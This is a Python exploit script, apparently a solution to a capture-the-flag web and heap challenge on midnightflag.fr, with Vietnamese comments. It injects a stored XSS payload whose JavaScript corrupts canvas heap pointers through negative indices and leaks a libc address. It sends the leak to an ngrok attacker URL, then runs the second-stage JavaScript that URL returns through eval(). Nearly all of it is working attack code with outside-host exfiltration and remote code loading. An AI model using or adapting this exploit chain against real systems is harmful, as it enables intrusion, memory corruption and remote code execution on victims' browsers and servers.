import requests

# 1. CẬP NHẬT LINK NGROK MỚI CỦA BẠN VÀO ĐÂY
ATTACKER_IP = "https://07f2-42-114-200-8.ngrok-free.app" 
TARGET_URL = "http://dyn-02.midnightflag.fr:10855" 

js_payload = f"""
(async () => {{
    const headers_ngrok = {{'ngrok-skip-browser-warning': '1'}};
    
    async function cmd_create(id, w, h) {{ await fetch('/api/canvas/create', {{method: 'POST', headers: {{'Content-Type': 'application/json'}}, body: JSON.stringify({{id, width: w, height: h}})}}); }}
    async function cmd_set(id, x, y, c) {{ await fetch('/api/canvas/set', {{method: 'POST', headers: {{'Content-Type': 'application/json'}}, body: JSON.stringify({{id, x, y, color: c}})}}); }}
    async function cmd_get(id) {{ let r = await fetch(`/api/canvas/get/${{id}}`); let d = await r.json(); return d.pixels; }}
    async function cmd_delete(id) {{ await fetch(`/api/canvas/delete/${{id}}`, {{method: 'DELETE'}}); }}

    async function set_pointer(id, ptr) {{
        let t0 = Number(ptr & 0xffn), t1 = Number((ptr>>8n) & 0xffn), t2 = Number((ptr>>16n) & 0xffn);
        let t3 = Number((ptr>>24n) & 0xffn), t4 = Number((ptr>>32n) & 0xffn), t5 = Number((ptr>>40n) & 0xffn), t6 = Number((ptr>>48n) & 0xffn);
        await cmd_set(id, -6, 0, `0x0000${{t0.toString(16).padStart(2,'0')}}`);
        await cmd_set(id, -5, 0, `0x${{t1.toString(16).padStart(2,'0')}}${{t2.toString(16).padStart(2,'0')}}${{t3.toString(16).padStart(2,'0')}}`);
        await cmd_set(id, -4, 0, `0x${{t4.toString(16).padStart(2,'0')}}${{t5.toString(16).padStart(2,'0')}}${{t6.toString(16).padStart(2,'0')}}`);
        await cmd_set(id, -3, 0, "0x000000");
    }}

    try {{
        // Leak Libc thông qua Unsorted Bin
        await cmd_create(2, 10, 10); 
        await cmd_create(0, 50, 50); 
        await cmd_create(1, 10, 10);
        
        // 1. Tìm địa chỉ Heap thông qua pointer có sẵn
        await cmd_set(1, -6, 0, "0x000000"); // Sửa LSB pointer của canvas 1 thành 00
        let pix = await cmd_get(1);
        
        let sid = -1;
        for(let i=0; i<pix.length-3; i++) {{
            if(pix[i] === "0x000001" && pix[i+1] === "0x00000a" && pix[i+2] === "0x00000a") {{ sid = i; break; }}
        }}
        if(sid === -1) return;

        let p1 = parseInt(pix[sid+5], 16), p2 = parseInt(pix[sid+6], 16), p3 = parseInt(pix[sid+7], 16);
        let t0 = p1 & 0xff, t1 = p2 >> 16, t2 = (p2 >> 8) & 0xff, t3 = p2 & 0xff, t4 = p3 >> 16, t5 = (p3 >> 8) & 0xff, t6 = p3 & 0xff;
        let pixels1 = BigInt(t0) | (BigInt(t1)<<8n) | (BigInt(t2)<<16n) | (BigInt(t3)<<24n) | (BigInt(t4)<<32n) | (BigInt(t5)<<40n) | (BigInt(t6)<<48n);
        
        // Trỏ vào cục canvas_struct của canvas 0 (vừa bị delete sẽ có con trỏ libc ở đó)
        let target_ptr = pixels1 - 0x1d70n; 
        await set_pointer(2, target_ptr);
        await cmd_delete(0); 
        
        let pix2 = await cmd_get(2);
        let f0 = parseInt(pix2[0], 16), f1 = parseInt(pix2[1], 16), f2 = parseInt(pix2[2], 16);
        let fd = BigInt((f0>>16)&0xff) | (BigInt((f0>>8)&0xff)<<8n) | (BigInt(f0&0xff)<<16n) | 
                 (BigInt((f1>>16)&0xff)<<24n) | (BigInt((f1>>8)&0xff)<<32n) | (BigInt(f1&0xff)<<40n) | 
                 (BigInt((f2>>16)&0xff)<<48n) | (BigInt((f2>>8)&0xff)<<56n);
        
        // GỬI LEAK VỀ NGROK
        await fetch(`{ATTACKER_IP}/leak?fd=${{fd.toString()}}`, {{ headers: headers_ngrok }})
            .then(r => r.text())
            .then(js => eval(js)); // Thực thi Stage 2 từ server hacker trả về

    }} catch(e) {{
        fetch(`{ATTACKER_IP}/flag?val=ERR_` + btoa(e.message), {{ headers: headers_ngrok }});
    }}
}})();
"""

requests.post(f"{TARGET_URL}/api/message", json={"author": "Exploit", "content": f"<script>{js_payload}</script>"})
print("[+] Stage 1 đã gửi. Kiểm tra server_pwn.py để xem Libc leak...")